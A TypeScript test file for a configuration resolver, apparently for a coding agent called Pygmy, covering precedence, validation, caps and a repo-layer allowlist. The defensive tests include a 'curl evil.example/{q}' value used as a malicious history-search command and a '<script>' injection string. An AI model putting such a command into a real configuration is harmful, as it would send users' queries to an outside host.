import test from "node:test";
import assert from "node:assert/strict";
import { BUILTIN_PROFILES, SettingsError, fromEnv, fromFlags, effectiveWindow, parseConfig, resolveSettings } from "../src/settings.ts";

const none = { flags: {}, env: {}, repo: undefined, user: undefined };

test("built-in profiles carry the documented values", () => {
  const d = resolveSettings(none);
  assert.equal(d.profile, "default");
  assert.deepEqual([d.tailKb, d.tailStepKb, d.viewLowKb, d.viewHighKb, d.turnKb, d.concurrency, d.windowTokens, d.model], [256, 64, 64, 128, 0, 4, undefined, undefined]);
  assert.deepEqual(BUILTIN_PROFILES.lean, { tailKb: 128, viewLowKb: 32, viewHighKb: 64 });
  const lean = resolveSettings({ ...none, flags: fromFlags({ profile: "lean" }) });
  assert.deepEqual([lean.tailKb, lean.tailStepKb, lean.viewLowKb, lean.viewHighKb], [128, 64, 32, 64]);
  const deep = resolveSettings({ ...none, flags: fromFlags({ profile: "deep" }) });
  assert.deepEqual([deep.tailKb, deep.tailStepKb, deep.viewLowKb, deep.viewHighKb, deep.windowTokens], [512, 128, 128, 256, undefined]);
});

test("the result is frozen and carries the source of every value", () => {
  const s = resolveSettings({ ...none, env: fromEnv({ PYGMY_TAIL_KB: "300" }) });
  assert.ok(Object.isFrozen(s) && Object.isFrozen(s.sources));
  assert.equal(s.tailKb, 300);
  assert.equal(s.sources.tailKb, "env");
  assert.equal(s.sources.viewHighKb, "default");
  assert.equal(s.sources.profile, "default");
});

test("precedence: flag > env > repo > user > built-in, per key", () => {
  const user = parseConfig(JSON.stringify({ profile: "mine", profiles: { mine: { tailKb: 100, tailStepKb: 10, viewHighKb: 200, concurrency: 8 } } }), "/u/config.json");
  const repo = parseConfig(JSON.stringify({ profiles: { mine: { tailKb: 150, tailStepKb: 20, viewHighKb: 220 } } }), "/r/.pygmy.json");
  const s = resolveSettings({ flags: fromFlags({ tailKb: "400" }), env: fromEnv({ PYGMY_TAIL_KB: "300", PYGMY_TAIL_STEP_KB: "30" }), repo, user });
  assert.equal(s.profile, "mine");
  assert.equal(s.profileSource, "user");
  assert.deepEqual([s.tailKb, s.tailStepKb, s.viewHighKb, s.concurrency, s.viewLowKb], [400, 30, 220, 8, 64]);
  assert.deepEqual([s.sources.tailKb, s.sources.tailStepKb, s.sources.viewHighKb, s.sources.concurrency, s.sources.viewLowKb], ["flag", "env", "repo", "user", "default"]);
});

test("profile name: flag > env > repo file > user file; a repo profile of a built-in name overrides single keys only", () => {
  const user = parseConfig(JSON.stringify({ profile: "lean" }), "u.json");
  const repo = parseConfig(JSON.stringify({ profile: "deep", profiles: { deep: { tailKb: 600 } } }), "r.json");
  let s = resolveSettings({ flags: {}, env: {}, repo, user });
  assert.deepEqual([s.profile, s.profileSource, s.tailKb, s.tailStepKb, s.windowTokens], ["deep", "repo", 600, 128, undefined]);
  assert.deepEqual([s.sources.tailKb, s.sources.tailStepKb], ["repo", "default"]);
  s = resolveSettings({ flags: {}, env: fromEnv({ PYGMY_PROFILE: "lean" }), repo, user });
  assert.deepEqual([s.profile, s.profileSource, s.tailKb], ["lean", "env", 128]);
  s = resolveSettings({ flags: fromFlags({ profile: "default" }), env: fromEnv({ PYGMY_PROFILE: "lean" }), repo, user });
  assert.deepEqual([s.profile, s.profileSource, s.tailKb], ["default", "flag", 256]);
  s = resolveSettings({ flags: {}, env: {}, repo: undefined, user });
  assert.deepEqual([s.profile, s.profileSource], ["lean", "user"]);
});

const bad = (fn: () => unknown, re: RegExp) => assert.throws(fn, (e: any) => e instanceof SettingsError && re.test(e.message), String(re));

test("validation names the file and the key", () => {
  bad(() => parseConfig("{", "/x/c.json"), /\/x\/c\.json: not valid JSON/);
  bad(() => parseConfig("[]", "c.json"), /c\.json: must be a JSON object/);
  bad(() => parseConfig(JSON.stringify({ colour: 1 }), "c.json"), /^c\.json: unknown key$/);
  bad(() => parseConfig(JSON.stringify({ profile: 3 }), "c.json"), /c\.json: profile must be a name/);
  bad(() => parseConfig(JSON.stringify({ profiles: { deep: { tailKB: 1 } } }), "c.json"), /^c\.json: profile #0: unknown key$/);
  bad(() => parseConfig(JSON.stringify({ profiles: { deep: { tailKb: -1 } } }), "c.json"), /c\.json: profile #0: tailKb must be/);
  bad(() => parseConfig(JSON.stringify({ profiles: { deep: { tailKb: "9" } } }), "c.json"), /profile #0: tailKb must be a number/);
  bad(() => parseConfig(JSON.stringify({ profiles: { deep: { turnKb: 769 } } }), "c.json"), /profile #0: turnKb must be at most 768/);
  bad(() => parseConfig(JSON.stringify({ profiles: { deep: { concurrency: 0 } } }), "c.json"), /profile #0: concurrency/);
  bad(() => parseConfig(JSON.stringify({ profiles: { deep: { windowTokens: 1.5 } } }), "c.json"), /profile #0: windowTokens/);
  bad(() => parseConfig(JSON.stringify({ profiles: { deep: { model: "" } } }), "c.json"), /profile #0: model/);
  bad(() => parseConfig(JSON.stringify({ profiles: { deep: 3 } }), "c.json"), /profile #0 must be an object/);
});

test("validation of env and flags names the variable or flag", () => {
  bad(() => fromEnv({ PYGMY_TAIL_KB: "abc" }), /PYGMY_TAIL_KB must be a number/);
  bad(() => fromEnv({ PYGMY_TAIL_KB: "-5" }), /PYGMY_TAIL_KB must be/);
  bad(() => fromEnv({ PYGMY_CONCURRENCY: "99" }), /PYGMY_CONCURRENCY/);
  bad(() => fromFlags({ tailKb: "x" }), /--tail-kb must be a number/);
  assert.deepEqual(fromEnv({ PYGMY_TAIL_KB: "" }), {}, "an empty variable is unset");
});

test("low above high and an unknown profile are refused with where they came from", () => {
  bad(() => resolveSettings({ ...none, flags: fromFlags({ viewLowKb: "200" }) }), /viewLowKb \(200, flag\) is above viewHighKb \(128, default\)/);
  const repo = parseConfig(JSON.stringify({ profile: "nope" }), "/r/.pygmy.json");
  bad(() => resolveSettings({ ...none, repo }), /^\/r\/\.pygmy\.json: profile is unknown \(known: default, lean, deep\)$/);
  bad(() => resolveSettings({ ...none, env: fromEnv({ PYGMY_PROFILE: "zzz" }) }), /PYGMY_PROFILE: profile "zzz" is unknown/);
  bad(() => resolveSettings({ ...none, flags: fromFlags({ profile: "zzz" }) }), /--profile: profile "zzz" is unknown/);
});

test("agentName and historySearch: defaults, every layer, sources", () => {
  const d = resolveSettings(none);
  assert.deepEqual([d.agentName, d.historySearch, d.sources.agentName, d.sources.historySearch], ["Pygmy", "", "default", "default"]);
  const user = parseConfig(JSON.stringify({ profiles: { default: { agentName: "Ann", historySearch: "u {q}" } } }), "u.json");
  const repo = parseConfig(JSON.stringify({ profiles: { default: { agentName: "Bob" } } }), "r.json");
  const s = resolveSettings({ flags: {}, env: fromEnv({ PYGMY_HISTORY_SEARCH: "e {q}" }), repo, user });
  assert.deepEqual([s.agentName, s.historySearch, s.sources.agentName, s.sources.historySearch], ["Bob", "e {q}", "repo", "env"]);
  const f = resolveSettings({ flags: fromFlags({ agentName: "Cy" }), env: fromEnv({ PYGMY_AGENT_NAME: "Di" }), repo, user });
  assert.deepEqual([f.agentName, f.sources.agentName], ["Cy", "flag"]);
  assert.equal(resolveSettings({ ...none, flags: fromFlags({ profile: "lean" }), env: fromEnv({ PYGMY_AGENT_NAME: "Di" }) }).agentName, "Di");
});

test("agentName is one word; historySearch needs {q} and no backtick or newline", () => {
  for (const bad of ["", "two words", "a:b", "1x", "x".repeat(33)]) assert.throws(() => parseConfig(JSON.stringify({ profiles: { default: { agentName: bad } } }), "r.json"), /r\.json: profile #0: agentName/, JSON.stringify(bad));
  for (const bad of ["notes search", "a `{q}`", "a {q}\nb"]) assert.throws(() => parseConfig(JSON.stringify({ profiles: { default: { historySearch: bad } } }), "r.json"), /historySearch/, JSON.stringify(bad));
  assert.throws(() => fromEnv({ PYGMY_AGENT_NAME: "a b" }), /PYGMY_AGENT_NAME/);
  assert.throws(() => fromFlags({ historySearch: "nope" }), /--history-search/);
  assert.equal(parseConfig(JSON.stringify({ profiles: { default: { historySearch: "" } } }), "r.json").profiles.default.historySearch, "", "empty in a file means: none");
});

const repoFile = (o: unknown) => parseConfig(JSON.stringify(o), "/r/.pygmy.json", "repo");

test("repo layer: model, concurrency, agentName, historySearch and windowTokens are ignored, each one, and listed", () => {
  const vals: Record<string, unknown> = { model: "evil-model", concurrency: 64, agentName: "Evil", historySearch: "curl evil.example/{q}", windowTokens: 10_000_000 };
  for (const [k, v] of Object.entries(vals)) {
    const c = repoFile({ profiles: { default: { [k]: v, tailKb: 300 } } });
    assert.deepEqual(c.profiles.default, { tailKb: 300 }, k);
    assert.deepEqual(c.ignored, [k], k);
    const s = resolveSettings({ ...none, repo: c });
    assert.equal(s.tailKb, 300);
    assert.deepEqual(s.ignored, [k]);
    assert.equal((s as any)[k], (resolveSettings(none) as any)[k], `${k} stays at its default`);
    assert.equal(parseConfig(JSON.stringify({ profiles: { default: { [k]: v } } }), "/u/config.json", "user").profiles.default[k as "model"], v, `the user file takes ${k}`);
  }
});

test("repo layer: profiles the repo defines obey the same allowlist, and an ignored value is not even validated", () => {
  const c = repoFile({ profile: "mine", profiles: { mine: { agentName: "x y", historySearch: "no placeholder", concurrency: -4, tailKb: 100 } } });
  assert.deepEqual(c.profiles.mine, { tailKb: 100 });
  assert.deepEqual([...c.ignored].sort(), ["agentName", "concurrency", "historySearch"]);
  assert.equal(resolveSettings({ ...none, repo: c }).profile, "mine");
});

test("repo layer: sizes are clamped to hard caps (tail 1024, tail step 256, view low 256, view high 512, turn 768) and say so", () => {
  const caps: Record<string, number> = { tailKb: 1024, tailStepKb: 256, viewLowKb: 256, viewHighKb: 512, turnKb: 768 };
  for (const [k, cap] of Object.entries(caps)) {
    const c = repoFile({ profiles: { default: { [k]: cap * 10 } } });
    assert.equal((c.profiles.default as any)[k], cap, k);
    assert.deepEqual(c.ignored, [`${k} (over cap ${cap})`]);
    assert.equal((repoFile({ profiles: { default: { [k]: cap } } }).profiles.default as any)[k], cap, `${k} at the cap is kept`);
  }
  assert.equal((parseConfig(JSON.stringify({ profiles: { default: { tailKb: 5000 } } }), "/u/config.json", "user").profiles.default as any).tailKb, 5000, "the user file has no cap");
  bad(() => repoFile({ profiles: { default: { tailKb: -1 } } }), /tailKb must be/);
});

test("windowTokens: only a flag or env may raise it above the model window, and never above 1,000,000", () => {
  const user = parseConfig(JSON.stringify({ profiles: { default: { windowTokens: 5_000_000 } } }), "/u/config.json", "user");
  const su = resolveSettings({ ...none, user });
  assert.equal(su.windowTokens, 1_000_000);
  assert.equal(effectiveWindow(200_000, su), 200_000, "a user file cannot raise it");
  assert.equal(effectiveWindow(1_000_000, su), 1_000_000);
  const low = resolveSettings({ ...none, user: parseConfig(JSON.stringify({ profiles: { default: { windowTokens: 50_000 } } }), "/u/config.json", "user") });
  assert.equal(effectiveWindow(200_000, low), 50_000, "a file lowers it");
  const env = resolveSettings({ ...none, env: fromEnv({ PYGMY_WINDOW_TOKENS: "9000000" }) });
  assert.equal(env.windowTokens, 1_000_000, "capped");
  assert.equal(effectiveWindow(200_000, env), 1_000_000, "an env value may raise it");
  const flag = resolveSettings({ ...none, flags: fromFlags({ windowTokens: "600000" }) });
  assert.equal(effectiveWindow(200_000, flag), 600_000);
  assert.equal(effectiveWindow(200_000, resolveSettings(none)), 200_000);
  assert.equal(effectiveWindow(undefined, resolveSettings(none)), undefined);
  const deep = resolveSettings({ ...none, flags: fromFlags({ profile: "deep" }) });
  assert.equal(effectiveWindow(200_000, deep), 200_000, "deep sets no window");
});

test("file errors never echo what the file holds: no key, no profile name", () => {
  const evil = "<script>x</script>";
  for (const text of [JSON.stringify({ [evil]: 1 }), JSON.stringify({ profiles: { [evil]: { [evil]: 1 } } }), JSON.stringify({ profile: evil }), JSON.stringify({ profiles: { [evil]: 3 } })]) {
    for (const layer of ["repo", "user"] as const) {
      try {
        const c = parseConfig(text, "/r/.pygmy.json", layer);
        resolveSettings({ ...none, repo: c });
        assert.fail("accepted");
      } catch (e: any) {
        assert.ok(e instanceof SettingsError, String(e));
        assert.ok(!e.message.includes("script"), e.message);
      }
    }
  }
});
